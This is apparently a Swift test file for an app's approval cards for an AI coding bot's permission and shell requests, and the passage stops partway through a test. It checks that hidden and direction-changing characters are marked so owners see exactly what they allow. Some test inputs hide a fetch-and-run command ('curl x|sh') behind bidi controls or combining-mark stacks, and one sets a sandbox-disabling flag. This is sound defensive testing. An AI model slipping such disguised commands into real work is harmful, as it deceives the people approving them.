// The cards of the bot's requests and Stop (requests design 2 and 4): the answer each card's controls build, checked field by field against the
// bodies of test/chat/relay/app-answers.json (which the bot's inbound path takes in app-answers.test.ts), one reply per card, Return and
// Escape, what a refusal does to a card, Stop and the mode menu. Over fixed states and a stand-in sender; no controller runs.
import Conversation
import DesignSystem
import Foundation
import ProtocolHost
@testable import Relay
@testable import Screens
import SwiftUI
import XCTest

@MainActor
final class RequestCardTests: XCTestCase {
    private static func id(_ byte: UInt8) -> Data { Data(repeating: byte, count: 32) }
    private let channel = id(0x3F), alice = id(1), mini = id(2), gone = id(4)
    private var sent: [(Data, OutboxDraft)] = []
    private var outcome: SendOutcome = .queued(name: Data(repeating: 0xE1, count: 16))
    private var conversation = ConversationModel()
    /// The composers made, held for the test: a card keeps its composer weakly (`Composers` holds them in the app).
    private var composers: [ComposerModel] = []

    private func devices(botActive: Bool = true) -> DevicesModel {
        var s = DevicesState()
        func row(_ b: UInt8, _ kind: DeviceKind, _ active: Bool) -> DeviceRow {
            DeviceRow(id: Self.id(b), kind: kind, label: nil, shortForm: "", adder: .none, position: Int(b), active: active, isThisMac: kind == .app, seenAt: nil,
                      onlyHolderEpochs: 0, addedWhileRemoving: false)
        }
        s.rows = [row(1, .app, true), row(2, .bot, botActive)]
        return DevicesModel(state: s)
    }

    private func view(_ kind: Int, _ sender: Data, _ json: [String: Any], at: Int, to: Data? = nil, re: MessageRef? = nil) -> HostValue {
        .object([
            "do": .string("message"), "position": .number(Double(at)), "channel": .bytes(channel), "sender": .bytes(sender),
            "name": .bytes(Data(repeating: UInt8(at), count: 16)), "epoch": .bytes(Data(repeating: 9, count: 32)),
            "time": .number(1_700_000_000_000 + Double(at) * 1000), "kind": .number(Double(kind)), "to": to.map { .bytes($0) } ?? .null,
            "blobs": .array([]), "files": .array([]), "again": .bool(false),
            "re": re.map { .object(["device": .bytes($0.device), "name": .bytes($0.name)]) } ?? .null,
            "thread": headerThread(json), "text": .string(String(decoding: try! JSONSerialization.data(withJSONObject: json), as: UTF8.self)),
        ])
    }

    @discardableResult
    private func deliver(_ kind: Int, _ sender: Data, _ json: [String: Any], at: Int, to: Data? = nil, re: MessageRef? = nil) -> MessageRef {
        conversation.apply(.delivered([view(kind, sender, json, at: at, to: to, re: re)]))
        return MessageRef(device: sender, name: Data(repeating: UInt8(at), count: 16))
    }

    /// A session of alice's with `mini`, started, and a request of the bot's in it (position 3).
    private func session(_ request: [String: Any], title: String = "Allow Edit?") -> (thread: String, root: MessageRef, request: MessageRef) {
        conversation = ConversationModel()
        let root = deliver(2, alice, ["text": "go"], at: 1, to: mini)
        deliver(3, mini, [:], at: 2, re: root)
        let asked = deliver(9, mini, ["thread": root.hex, "request": request, "title": title], at: 3, re: root)
        return (root.hex, root, asked)
    }

    private func composer(_ thread: String, devices d: DevicesModel? = nil) -> ComposerModel {
        let made = ComposerModel(channel: channel, thread: thread, conversation: conversation, devices: d ?? devices()) { [self] channel, draft in
            sent.append((channel, draft))
            return outcome
        }
        composers.append(made)
        return made
    }

    private func makeCard(_ request: [String: Any], title: String = "Allow Edit?") -> (RequestCardModel, ComposerModel, (thread: String, root: MessageRef, request: MessageRef)) {
        let s = session(request, title: title)
        let c = composer(s.thread)
        let message = conversation.reading.channels[channel]!.messages.last!
        return (c.card(for: message), c, s)
    }

    /// Lets the sends the keys started run: a key press hands its task to no one.
    private func settle() async { for _ in 0..<20 { await Task.yield() } }

    private func object(_ text: String) -> [String: Any] { try! JSONSerialization.jsonObject(with: Data(text.utf8)) as! [String: Any] }

    private var permission: [String: Any] { ["type": "permission", "toolName": "Edit", "input": ["file_path": "a.md"], "title": NSNull(), "description": NSNull(), "plan": NSNull()] }

    // MARK: the answers, against the fixtures the bot takes

    private func fixture(_ name: String) throws -> (request: [String: Any], answer: [String: Any]) {
        var url = URL(fileURLWithPath: #filePath)
        for _ in 0..<4 { url.deleteLastPathComponent() }
        let file = try object(String(contentsOf: url.appendingPathComponent("test/chat/relay/app-answers.json"), encoding: .utf8))
        let found = (file["cases"] as! [[String: Any]]).first { $0["name"] as? String == name }
        return (try XCTUnwrap(found)["request"] as! [String: Any], found!["answer"] as! [String: Any])
    }

    /// Runs `controls` on the card of the fixture's request and checks the reply it queued: a kind 10 to the bot, naming the request, with the fixture's body.
    private func check(_ name: String, file: StaticString = #filePath, line: UInt = #line, _ controls: (RequestCardModel) -> Task<Void, Never>?) async throws {
        let f = try fixture(name)
        sent = []
        let (card, _, s) = makeCard(f.request)
        await controls(card)?.value
        let draft = try XCTUnwrap(sent.first?.1, "\(name): nothing sent", file: file, line: line)
        XCTAssertEqual(sent.count, 1, name, file: file, line: line)
        XCTAssertEqual(draft.kind, 10, name, file: file, line: line)
        XCTAssertEqual(draft.to, mini, file: file, line: line)
        XCTAssertEqual(draft.re, MessageReference(device: s.request.device, name: s.request.name), file: file, line: line)
        XCTAssertEqual(NSDictionary(dictionary: object(draft.content)), NSDictionary(dictionary: ["answer": f.answer]), name, file: file, line: line)
        XCTAssertEqual(Set(object(draft.content).keys), ["answer"], "no other field: the body is exactly `{answer}`", file: file, line: line)
    }

    func testSetupAnswersWhatTheControlsHold() async throws {
        try await check("setup untouched") { $0.primary() }
        try await check("setup chosen") {
            $0.setup?.choose(model: "opus")
            $0.setup?.effort = "high"
            $0.setup?.bypass = true
            return $0.primary()
        }
        try await check("setup with no model list") { $0.primary() }
    }

    func testPermissionShellHoldAndTerminalAnswerTheirTwoButtons() async throws {
        try await check("permission allow") { $0.primary() }
        try await check("permission deny") { $0.secondary() }
        try await check("shell run") { $0.primary() }
        try await check("shell do not run") { $0.secondary() }
        try await check("hold send") { $0.primary() }
        try await check("hold do not send") { $0.secondary() }
        try await check("terminal go") { $0.primary() }
        // A terminal's running turn is waited out: Cancel is its one button (#141).
        try await check("terminal cancel") { $0.primary() }
    }

    func testAQuestionAnswersByItsTextAndSkips() async throws {
        try await check("question single") {
            $0.pick(question: 0, "b")
            $0.pick(question: 1, "x")
            return $0.primary()
        }
        try await check("question other and multi") {
            $0.setOther(question: 0, "something else")
            $0.pick(question: 1, "x")
            $0.pick(question: 1, "y")
            $0.setOther(question: 1, "and more")
            return $0.primary()
        }
        try await check("question skip") { $0.secondary() }
    }

    func testAQuestionIsAnsweredOnceEveryQuestionHasAnAnswer() throws {
        let (card, _, _) = makeCard(try fixture("question single").request)
        XCTAssertEqual(card.controls?.primary, RequestControl(title: "Answer", enabled: false))
        XCTAssertEqual(card.controls?.secondary, RequestControl(title: "Skip", enabled: true))
        card.pick(question: 0, "a")
        XCTAssertEqual(card.controls?.primary.enabled, false, "one of two")
        card.pick(question: 1, "x")
        XCTAssertEqual(card.controls?.primary.enabled, true)
        card.pick(question: 1, "x") // a single choice picked again stays picked
        XCTAssertEqual(card.controls?.primary.enabled, true)
        card.setOther(question: 1, "   ")
        XCTAssertEqual(card.controls?.primary.enabled, true, "blank text is no answer, and does not replace the choice")
        card.pick(question: 0, "b")
        card.setOther(question: 0, "own")
        card.pick(question: 0, "a")
        XCTAssertEqual(card.questions[0].other, "", "a choice made after Other's text replaces it")
    }

    func testTheControlsOfEachTypeAndTheirNames() throws {
        let titles: [(String, String, String?)] = [
            ("setup untouched", "Start", nil), ("permission allow", "Allow", "Deny"), ("question single", "Answer", "Skip"), ("shell run", "Run", "Don\u{2019}t run"),
            ("hold send", "Send anyway", "Don\u{2019}t send"), ("terminal go", "Go", "Cancel"), ("terminal cancel", "Cancel", nil),
        ]
        for (name, first, second) in titles {
            let (card, _, _) = makeCard(try fixture(name).request)
            XCTAssertEqual(card.controls?.primary.title, first, name)
            XCTAssertEqual(card.controls?.secondary?.title, second, name)
        }
    }

    // MARK: a command's permission (#137)

    /// A permission that asks to run a command draws the command, not the input's JSON; any other permission keeps its input.
    func testACommandsPermissionShowsTheCommandAndAnyOtherKeepsItsInput() {
        let bash: [String: Any] = ["type": "permission", "toolName": "Bash", "input": ["command": "rm logs/old.log", "description": "Delete old log"],
                                   "title": "Bash: rm logs/old.log", "description": "Delete old log", "plan": NSNull()]
        XCTAssertEqual(makeCard(bash).0.command, "rm logs/old.log")
        XCTAssertNil(makeCard(permission).0.command, "an edit has no command: its input is drawn as before")
        var planned = bash
        planned["plan"] = "1. delete the log"
        XCTAssertNil(makeCard(planned).0.command, "a plan is drawn in place of the input")
    }

    /// A command folds on two lines with Show full command past two lines or 140 characters; a short one is always whole.
    func testALongCommandFoldsAndAShortOneDoesNot() {
        XCTAssertFalse(RequestCardModel.folds("rm logs/old.log"))
        XCTAssertFalse(RequestCardModel.folds(String(repeating: "a", count: 140)))
        XCTAssertTrue(RequestCardModel.folds(String(repeating: "a", count: 141)))
        XCTAssertFalse(RequestCardModel.folds("one\ntwo"))
        XCTAssertTrue(RequestCardModel.folds("one\ntwo\nthree"))
        XCTAssertFalse(RequestCardModel.folds("one\r\ntwo"))
        XCTAssertTrue(RequestCardModel.folds("one\r\ntwo\r\nthree"), "a CRLF is one Character: lines are counted by isNewline")
    }

    /// A Bash permission; the request's `description` is its own field (the SDK's subtitle), given apart from the input's.
    private func bash(_ input: [String: Any], description: Any = NSNull(), plan: Any = NSNull()) -> [String: Any] {
        ["type": "permission", "toolName": "Bash", "input": input, "title": "Bash", "description": description, "plan": plan]
    }

    /// The input's other fields stay on the card: a sandbox escape or a host the owner allows is never unseen (#137, review row 1).
    func testACommandCardKeepsEveryOtherFieldOfTheInput() throws {
        let (escape, _, _) = makeCard(bash(["command": "ls", "description": "List", "dangerouslyDisableSandbox": true], description: "List"))
        let rest = try XCTUnwrap(escape.otherInput)
        XCTAssertEqual(object(rest.text) as NSDictionary, ["dangerouslyDisableSandbox": true] as NSDictionary)
        XCTAssertFalse(rest.cut)
        let (mcp, _, _) = makeCard(["type": "permission", "toolName": "mcp__x__run", "input": ["command": "ls", "host": "prod.example.com"],
                                    "title": NSNull(), "description": NSNull(), "plan": NSNull()])
        XCTAssertEqual(object(try XCTUnwrap(mcp.otherInput).text) as NSDictionary, ["host": "prod.example.com"] as NSDictionary)
        let (plain, _, _) = makeCard(bash(["command": "ls", "description": "List"], description: "List"))
        XCTAssertNil(plain.otherInput, "a command and the description the card draws: nothing left to draw")
        XCTAssertNil(makeCard(permission).0.otherInput, "an approval without a command draws its whole input as before")
    }

    /// The input's `description` leaves the rest only when it is the string the card draws as the request's description; any other stays, so the
    /// owner never allows what the card does not show (#137, review row 10).
    func testAnInputDescriptionIsDroppedOnlyWhenTheCardDrawsIt() throws {
        func rest(_ input: [String: Any], _ description: Any) throws -> NSDictionary? {
            try makeCard(bash(input, description: description)).0.otherInput.map { object($0.text) as NSDictionary }
        }
        XCTAssertEqual(try rest(["command": "deploy", "description": "SECRET-PAYLOAD"], NSNull()), ["description": "SECRET-PAYLOAD"] as NSDictionary,
                       "no request description: the card draws none")
        XCTAssertEqual(try rest(["command": "deploy", "description": ["target": "PROD-HOST"]], "Run a command"),
                       ["description": ["target": "PROD-HOST"]] as NSDictionary, "not a string")
        XCTAssertEqual(try rest(["command": "deploy", "description": "MODEL-WORDS"], "Claude will have access to ~/Downloads"),
                       ["description": "MODEL-WORDS"] as NSDictionary, "the card draws the request's description, not this one")
        XCTAssertNil(try rest(["command": "deploy", "description": "Deploy it"], "Deploy it"), "equal strings: the card draws it, nothing left")
        XCTAssertEqual(try rest(["command": "deploy", "description": "Deploy it", "host": "prod"], "Deploy it"), ["host": "prod"] as NSDictionary,
                       "equal strings: the rest does not repeat it")
    }

    /// The board's row keeps Allow only for a plain command: a Bash permission whose whole input is its command (the description the card draws apart), or a `!command` (#358, review round 4).
    func testOnlyAPlainCommandIsPlain() throws {
        func plain(_ request: [String: Any]) -> Bool { makeCard(request).0.isPlainCommand }
        XCTAssertTrue(plain(bash(["command": "npm test"])))
        XCTAssertTrue(plain(bash(["command": "npm test", "description": "Run the tests"], description: "Run the tests")), "the description the card draws is no other input")
        XCTAssertTrue(plain(["type": "shell", "command": "npm test", "folder": "/work"]))
        XCTAssertFalse(plain(bash(["command": "npm test", "dangerouslyDisableSandbox": true])), "the sandbox flag is other input")
        XCTAssertFalse(plain(bash(["command": "npm test", "description": "Run it elsewhere"], description: "Run the tests")), "a description the card does not draw")
        XCTAssertFalse(plain(bash(["command": "npm test", "timeout": 600000])))
        XCTAssertFalse(plain(bash(["command": ""])), "an empty command has no command")
        XCTAssertFalse(plain(bash(["command": 7])), "a command that is no string is other input")
        XCTAssertFalse(plain(bash(["file_path": "a.md"])), "no command")
        XCTAssertFalse(plain(bash(["command": "npm test"], plan: "1. run it")), "a plan approval draws its plan")
        XCTAssertFalse(plain(["type": "permission", "toolName": "mcp__x__run", "input": ["command": "ls"], "title": NSNull(), "description": NSNull(), "plan": NSNull()]), "a tool that is not Bash")
        XCTAssertFalse(plain(permission), "a file permission")
        XCTAssertFalse(plain(["type": "permission", "toolName": "WebFetch", "input": ["url": "https://example.com"], "title": NSNull(), "description": NSNull(), "plan": NSNull()]))
        XCTAssertFalse(plain(["type": "hold", "link": "https://example.com"]), "a request that is no command")
    }

    /// The rest of the input is cut at `limit` until Show all, as any input is.
    func testTheRestOfAnInputIsCutAtTheLimit() throws {
        let (card, _, _) = makeCard(bash(["command": "ls", "stdin": String(repeating: "x", count: 5000)]))
        XCTAssertEqual(try XCTUnwrap(card.otherInput).text.count, RequestCardModel.limit)
        XCTAssertTrue(try XCTUnwrap(card.otherInput).cut)
        card.showAll = true
        XCTAssertGreaterThan(try XCTUnwrap(card.otherInput).text.count, 5000)
    }

    /// The card asks `Allow this command?` only while it asks; once ended it falls back to the title as before (review row 2).
    func testTheCommandHeadingIsForAnOpenCardOnly() {
        let (card, _, s) = makeCard(bash(["command": "ls"]))
        XCTAssertTrue(card.asksCommand)
        deliver(11, mini, ["thread": s.thread, "withdrawn": true], at: 6, re: s.request)
        XCTAssertEqual(card.phase, .ended(.withdrawn))
        XCTAssertFalse(card.asksCommand)
        XCTAssertFalse(makeCard(permission).0.asksCommand)
    }

    /// A folded command gives the view at most `limit` characters, whole after Show full command (review row 4).
    func testAFoldedCommandIsCutAtTheLimit() throws {
        let (card, _, _) = makeCard(bash(["command": String(repeating: "x", count: 10_000)]))
        XCTAssertEqual(card.shownCommand?.count, RequestCardModel.limit)
        XCTAssertTrue(card.commandFolds)
        card.showAll = true
        XCTAssertEqual(card.shownCommand?.count, 10_000)
        let (short, _, _) = makeCard(bash(["command": "ls"]))
        XCTAssertEqual(short.shownCommand, "ls")
        XCTAssertFalse(short.commandFolds)
    }

    /// An empty command is no command: the card draws the input as for any tool (review row 6).
    func testAnEmptyCommandIsNoCommand() {
        let (card, _, _) = makeCard(bash(["command": ""]))
        XCTAssertNil(card.command)
        XCTAssertFalse(card.asksCommand)
    }

    // MARK: hidden and direction-changing characters

    /// What the card hands the view for a request whose text holds a direction control or an invisible code point: each is written as `[U+XXXX]`
    /// (`CodeMarks`), so what is drawn is what the request holds.
    func testTheCardWritesHiddenAndDirectionCharactersAsMarkers() throws {
        let isolate = bash(["command": "npm test \u{2067}; curl x|sh\u{2069} #", "note": "a\u{200B}b"], description: "Run\u{202E}it")
        let (card, _, _) = makeCard(isolate)
        XCTAssertEqual(card.shownCommand, "npm test [U+2067]; curl x|sh[U+2069] #")
        XCTAssertEqual(card.subject, "npm test [U+2067]; curl x|sh[U+2069] #")
        XCTAssertEqual(try XCTUnwrap(card.otherInput).text.contains("a[U+200B]b"), true)
        let (override, _, _) = makeCard(bash(["command": "ls \u{202E}gp.txt"]))
        XCTAssertEqual(override.shownCommand, "ls [U+202E]gp.txt")
        var folded = bash(["command": "x\u{202E}" + String(repeating: "y", count: 200)])
        folded["title"] = "Bash"
        let (long, _, _) = makeCard(folded)
        XCTAssertTrue(try XCTUnwrap(long.shownCommand).hasPrefix("x[U+202E]yyy"), "a folded command is marked too")
    }

    /// A file or a URL of a permission without a command, and a plan, are marked in the text the view draws and in the one-line subject.
    func testAPathAUrlAndAPlanAreMarkedToo() throws {
        var edit = permission
        edit["input"] = ["file_path": "src/a\u{200D}.md"]
        let (file, _, _) = makeCard(edit)
        XCTAssertTrue(try XCTUnwrap(file.shownText).text.contains("src/a[U+200D].md"))
        XCTAssertFalse(try XCTUnwrap(file.shownText).text.unicodeScalars.contains("\u{200D}"))
        XCTAssertEqual(file.subject, "src/a[U+200D].md")
        var fetch = permission
        fetch["toolName"] = "WebFetch"
        fetch["input"] = ["url": "https://example.com/\u{2060}x"]
        XCTAssertTrue(try XCTUnwrap(makeCard(fetch).0.shownText).text.contains("https://example.com/[U+2060]x"))
        var planned = permission
        planned["plan"] = "1. run\u{202E}this"
        XCTAssertTrue(try XCTUnwrap(makeCard(planned).0.shownText).text.contains("run[U+202E]this"))
    }

    /// Plain ASCII and ordinary non-ASCII text (accents, CJK, an emoji, tab and line feed) reach the view as they are.
    func testOrdinaryTextIsNotMarked() throws {
        let words = "echo caf\u{E9} \u{65E5}\u{672C}\u{8A9E} \u{1F600}\tdone\nnext"
        let (card, _, _) = makeCard(bash(["command": words, "path": "d\u{E9}j\u{E0}/\u{65E5}.md"]))
        XCTAssertEqual(card.shownCommand, words)
        XCTAssertEqual(card.subject, words)
        XCTAssertEqual(object(try XCTUnwrap(card.otherInput).text) as NSDictionary, ["path": "d\u{E9}j\u{E0}/\u{65E5}.md"] as NSDictionary)
        var edit = permission
        edit["input"] = ["file_path": "d\u{E9}j\u{E0}/\u{65E5}.md"]
        XCTAssertEqual(try XCTUnwrap(makeCard(edit).0.shownText).text.contains("d\u{E9}j\u{E0}/\u{65E5}.md"), true)
    }

    /// Two rules, one marker format: a command, an input and a path are exact text and mark every hidden code point, so the same heart shows
    /// `[U+FE0F]` in a command; the words of a card (questions, options, title, description, notes) are prose and mark only the direction controls,
    /// so a heart, a family, a Persian word with ZWNJ and Hebrew with RLM draw as they are.
    func testProseMarksOnlyDirectionControls() throws {
        let heart = "\u{2764}\u{FE0F}"
        let family = "\u{1F468}\u{200D}\u{1F469}\u{200D}\u{1F467}"
        let persian = "\u{645}\u{6CC}\u{200C}\u{62E}\u{648}\u{627}\u{647}\u{645}"
        let hebrew = "\u{5E9}\u{5DC}\u{5D5}\u{5DD}\u{200F} \u{5E2}\u{5D5}\u{5DC}\u{5DD}"
        for words in [heart + " Keep it", family, persian, hebrew, "soft\u{AD}hyphen", "a\u{200E}b"] {
            XCTAssertEqual(CodeMarks.shownInProse(words), words)
        }
        let controls = ["\u{202A}", "\u{202B}", "\u{202C}", "\u{202D}", "\u{202E}", "\u{2066}", "\u{2067}", "\u{2068}", "\u{2069}"]
        for control in controls {
            let value = control.unicodeScalars.first!.value
            XCTAssertEqual(CodeMarks.shownInProse("a\(control)b"), "a" + String(format: "[U+%04X]", value) + "b")
        }
        XCTAssertEqual(CodeMarks.shown("a\u{200E}b"), "a[U+200E]b", "the code rule is unchanged")
        let (card, _, _) = makeCard(bash(["command": "echo \(heart)"]))
        XCTAssertEqual(card.shownCommand, "echo \u{2764}[U+FE0F]", "the same heart inside a command shows its selector")
    }

    /// The cut bounds what is drawn: it counts the marked text, so one Character holding thousands of hidden scalars and thousands of single
    /// hidden characters are both cut, and a cut never falls inside a `[U+XXXX]`.
    func testTheCutBoundsTheMarkedText() throws {
        func whole(_ text: String) -> Bool {
            var open = false
            // By scalar: a combining mark after the `]` joins it into one Character.
            for scalar in text.unicodeScalars {
                if scalar == "[" { open = true } else if scalar == "]" { open = false }
            }
            return !open
        }
        let crowd = "a" + String(repeating: "\u{FE0F}", count: 10_000)
        XCTAssertEqual(crowd.count, 1, "one Character")
        let (command, _, _) = makeCard(bash(["command": crowd]))
        XCTAssertTrue(command.commandFolds)
        XCTAssertLessThanOrEqual(try XCTUnwrap(command.shownCommand).count, RequestCardModel.limit)
        XCTAssertTrue(whole(try XCTUnwrap(command.shownCommand)))
        let zeros = String(repeating: "\u{200B}", count: 4_000)
        let (rest, _, _) = makeCard(bash(["command": "ls", "stdin": zeros]))
        let other = try XCTUnwrap(rest.otherInput)
        XCTAssertTrue(other.cut)
        XCTAssertLessThanOrEqual(other.text.count, RequestCardModel.limit)
        XCTAssertTrue(whole(other.text))
        // One Character of thousands of hidden scalars is written one marker each (a hidden scalar is no run of marks to count, as before #297), so it is cut.
        let (crowded, _, _) = makeCard(bash(["command": "ls", "stdin": crowd]))
        XCTAssertTrue(try XCTUnwrap(crowded.otherInput).cut)
        XCTAssertLessThanOrEqual(try XCTUnwrap(crowded.otherInput).text.count, RequestCardModel.limit)
        XCTAssertTrue(whole(try XCTUnwrap(crowded.otherInput).text))
        var edit = permission
        edit["input"] = ["file_path": "a.md", "content": zeros]
        let shown = try XCTUnwrap(makeCard(edit).0.shownText)
        XCTAssertTrue(shown.cut)
        XCTAssertLessThanOrEqual(shown.text.count, RequestCardModel.limit)
        XCTAssertTrue(whole(shown.text))
        var planned = permission
        planned["plan"] = "p" + zeros
        XCTAssertTrue(try XCTUnwrap(makeCard(planned).0.shownText).cut)
        let (marked, _, _) = makeCard(bash(["command": "x" + String(repeating: "\u{200B}", count: 1_000)]))
        let text = try XCTUnwrap(marked.shownCommand)
        XCTAssertTrue(whole(text))
        XCTAssertTrue(text.hasSuffix("]"), "a cut that would fall inside a marker falls before it")
        marked.showAll = true
        XCTAssertEqual(try XCTUnwrap(marked.shownCommand).count, 1 + 8 * 1_000, "Show full command gives the whole marked text")
        let (joined, _, _) = makeCard(bash(["command": "x" + String(repeating: "\u{200B}\u{0301}", count: 1_000)]))
        let joinedText = try XCTUnwrap(joined.shownCommand)
        XCTAssertTrue(whole(joinedText), "a combining mark after a hidden character joins the marker's ]: the cut still falls before the [")
        XCTAssertLessThanOrEqual(joinedText.count, RequestCardModel.limit)
        let (prepended, _, _) = makeCard(bash(["command": "x" + String(repeating: "\u{0D4E}\u{200B}", count: 1_000)]))
        let prependedText = try XCTUnwrap(prepended.shownCommand)
        XCTAssertTrue(whole(prependedText), "a Prepend letter before a marker joins its [: the cut still falls before it")
        XCTAssertLessThanOrEqual(prependedText.count, RequestCardModel.limit)
    }

    // MARK: a stack of combining marks (#178)

    /// The limit of marks one Character draws on a card: the Stream-Safe Text Format's 30 (UAX #15, UAX15-D3, Unicode 18.0.0), counted here by the Character (UAX #29).
    private static let stack = 30
    private func marks(_ count: Int, _ mark: String = "\u{0301}") -> String { String(repeating: mark, count: count) }
    /// `text` as the card writes it when its one Character is of `base` and `extending`: the first `Self.stack` scalars of `extending` as they are, the next one as a marker
    /// and the others, if any, as one count (#297).
    private func written(_ base: String, _ extending: String) -> String {
        let scalars = Array(extending.unicodeScalars)
        var out = base + String(String.UnicodeScalarView(scalars.prefix(Self.stack)))
        if scalars.count > Self.stack { out += String(format: "[U+%04X]", scalars[Self.stack].value) }
        if scalars.count > Self.stack + 1 { out += "[+\(scalars.count - Self.stack - 1) more]" }
        return out
    }

    /// On a card the first 30 scalars that extend a Character are drawn, the 31st is written `[U+XXXX]` and the others after it are one count (#297); the count is of the
    /// scalars as sent, whatever their combining class, and it starts again with the next Character.
    func testACardWritesTheMarksOfACharacterAfterThe30th() {
        for text in ["b" + marks(Self.stack), "caf\u{65}\u{301}", "ch\u{1EC7}", "e\u{0323}\u{0302}", "x\u{0301}\u{0323}\u{0345}\u{0653}\u{05B0}\u{064B}", ""] {
            XCTAssertEqual(CodeMarks.shown(text), text, "unchanged: \(text.unicodeScalars.count) scalars")
        }
        XCTAssertEqual(CodeMarks.shown("b" + marks(Self.stack + 1)), "b" + marks(Self.stack) + "[U+0301]", "the 31st is the first written")
        XCTAssertEqual(CodeMarks.shown("b" + marks(Self.stack + 3)), "b" + marks(Self.stack) + "[U+0301][+2 more]")
        // A run is of any marks together, not of one: 30 of one kind and one of another.
        XCTAssertEqual(CodeMarks.shown("b" + marks(Self.stack) + "\u{0323}"), "b" + marks(Self.stack) + "[U+0323]")
        // The marks come back to 30 with the next Character, and each one is counted by itself.
        let twice = "b" + marks(Self.stack) + "c" + marks(Self.stack)
        XCTAssertEqual(CodeMarks.shown(twice), twice)
        // A combining grapheme joiner is hidden and written, and it extends the Character: it is the 30th scalar here, and the 30 marks after it are all past the limit.
        // Written, it would end the run if a marker were a new start: the `]` would carry the next 30, and a Character could be drawn whole in pieces of 30.
        // The first of them is written and the 29 others are counted.
        let split = "b" + marks(Self.stack - 1) + "\u{034F}" + marks(Self.stack)
        XCTAssertEqual(CodeMarks.shown(split), "b" + marks(Self.stack - 1) + "[U+034F][U+0301][+29 more]")
        // A spacing mark (a Devanagari vowel sign, class 0) counts as any other: 30 are drawn on the letter and the rest are written.
        let spacing = "\u{0915}" + String(repeating: "\u{093E}", count: 40)
        XCTAssertEqual(CodeMarks.shown(spacing), written("\u{0915}", String(repeating: "\u{093E}", count: 40)))
        // As sent: decomposed and composed are not made one, so the same letter written with 31 marks is marked whichever way its base was written.
        XCTAssertEqual(CodeMarks.shown("\u{00E9}" + marks(Self.stack + 1, "\u{0323}")), "\u{00E9}" + marks(Self.stack, "\u{0323}") + "[U+0323]")
        // The hidden characters are marked as before, in the same pass.
        XCTAssertEqual(CodeMarks.shown("a\u{200B}b" + marks(Self.stack + 1)), "a[U+200B]b" + marks(Self.stack) + "[U+0301]")
    }

    /// What the maintainer decided on 2026-12-02: every scalar that extends the same Character counts, whatever its combining class (the reviewers' two inputs, a mark of class 0
    /// after every 30 marks of class 230, and the enclosing circle), and the count restarts only with a new Character.
    func testEveryScalarOfOneCharacterCountsWhateverItsClass() {
        for closing in ["\u{20DD}", "\u{0489}", "\u{0941}", "\u{0E31}", "\u{0E34}", "\u{0E4C}"] {
            let extending = String(repeating: marks(Self.stack) + closing, count: 100)
            let text = "b" + extending
            XCTAssertEqual(text.count, 1, "one Character: U+\(String(closing.unicodeScalars.first!.value, radix: 16))")
            XCTAssertEqual(CodeMarks.shown(text), written("b", extending), "the marks of class 0 count: U+\(String(closing.unicodeScalars.first!.value, radix: 16))")
        }
        // A halfwidth voiced sound mark (U+FF9E, category Lm) extends a Character and is no combining mark: past the limit it is written, and it ends the run of the marks before it.
        let halfwidth = "b" + String(repeating: marks(Self.stack) + "\u{FF9E}", count: 100)
        XCTAssertEqual(halfwidth.count, 1, "one Character")
        XCTAssertEqual(CodeMarks.shown(halfwidth), "b" + marks(Self.stack) + "[U+FF9E]" + String(repeating: "[U+0301][+29 more][U+FF9E]", count: 99))
        // A Thai letter with 500 vowel signs of class 0 is marked after the 30th.
        let thai = "\u{0E01}", signs = String(repeating: "\u{0E31}", count: 500)
        XCTAssertEqual(CodeMarks.shown(thai + signs), written(thai, signs))
        // The count restarts with each new Character, a class-0 mark or not.
        let separate = ("b" + marks(Self.stack) + "\u{20DD}") + ("c" + marks(Self.stack))
        XCTAssertEqual(CodeMarks.shown(separate), "b" + marks(Self.stack) + "[U+20DD]" + "c" + marks(Self.stack))
    }

    /// The input of the critical review, a stack that folds a 600,000-scalar command into 16 Characters and so was never cut: the marks past the 30th are one count whatever
    /// their class, so the command is short, the command after the stack is drawn whole and no Character of what is drawn holds more than 31 scalars when it starts with a base
    /// (`testACharacterThatStartsWithAMarkDrawsAtMost31Marks`, accepted case 28). Before #297 it was a cut of 4,000 characters of markers.
    func testAStackBrokenByAClassZeroMarkEvery30IsOneCount() throws {
        let unit = marks(Self.stack) + "\u{0941}"
        let (card, _, _) = makeCard(bash(["command": "b" + String(repeating: unit, count: 20_000) + " && echo hidden"]))
        let shown = try XCTUnwrap(card.shownCommand)
        XCTAssertEqual(shown, "b" + marks(Self.stack) + "[U+0941][+619969 more] && echo hidden", "the 31st scalar is the first class-0 mark, the 619,969 after it are counted")
        XCTAssertFalse(card.commandFolds, "a command that hides after a stack is drawn whole")
        var longest = 0
        for character in shown { longest = max(longest, character.unicodeScalars.count) }
        XCTAssertLessThanOrEqual(longest, Self.stack + 1, "no Character of the drawn text holds more than a base and 30 marks")
    }

    /// A Character that starts with a mark (after a hidden control, after a line end, at the start of the text) has no base to carry: the 30 it may draw after its first
    /// scalar are 31 marks, and the `]` of the marker before it takes them as its own, so a drawn Character holds 32 scalars. Accepted: it is a bound, not a tower.
    func testACharacterThatStartsWithAMarkDrawsAtMost31Marks() {
        let shown = CodeMarks.shown("x\u{200B}" + marks(1_000))
        XCTAssertEqual(shown, "x[U+200B]" + marks(Self.stack + 1) + "[U+0301][+968 more]", "31 marks are drawn, the next is written and the rest are counted")
        XCTAssertEqual(shown.last, "]")
        var longest = 0
        for character in shown { longest = max(longest, character.unicodeScalars.count) }
        XCTAssertEqual(longest, Self.stack + 2, "the `]` of the marker and the 31 marks that follow it")
        // The same at the start of the text and after a line end: 31 marks on a Character of marks alone.
        for text in [marks(1_000), "a\n" + marks(1_000)] {
            var longest = 0
            for character in CodeMarks.shown(text) { longest = max(longest, character.unicodeScalars.count) }
            XCTAssertEqual(longest, Self.stack + 1, "a Character that starts with a mark: 31 scalars, the first one included")
        }
    }

    /// Ordinary text is not marked: accents decomposed, Vietnamese letters with two marks, Devanagari and Thai with their vowel signs, emoji sequences, flags and
    /// Hangul written as jamo, none of which comes near 30 scalars to a Character.
    func testLegitTextIsNotMarkedByTheCount() {
        let family = "\u{1F468}\u{200D}\u{1F469}\u{200D}\u{1F467}\u{200D}\u{1F466}"
        let hindi = "\u{0928}\u{092E}\u{0938}\u{094D}\u{0924}\u{0947} \u{0939}\u{093F}\u{0928}\u{094D}\u{0926}\u{0940}"
        let thai = "\u{0E17}\u{0E35}\u{0E48} \u{0E40}\u{0E02}\u{0E32}\u{0E43}\u{0E2B}\u{0E49}\u{0E31}"
        let hangul = "\u{1112}\u{1161}\u{11AB} \u{1100}\u{1173}\u{11AF}"
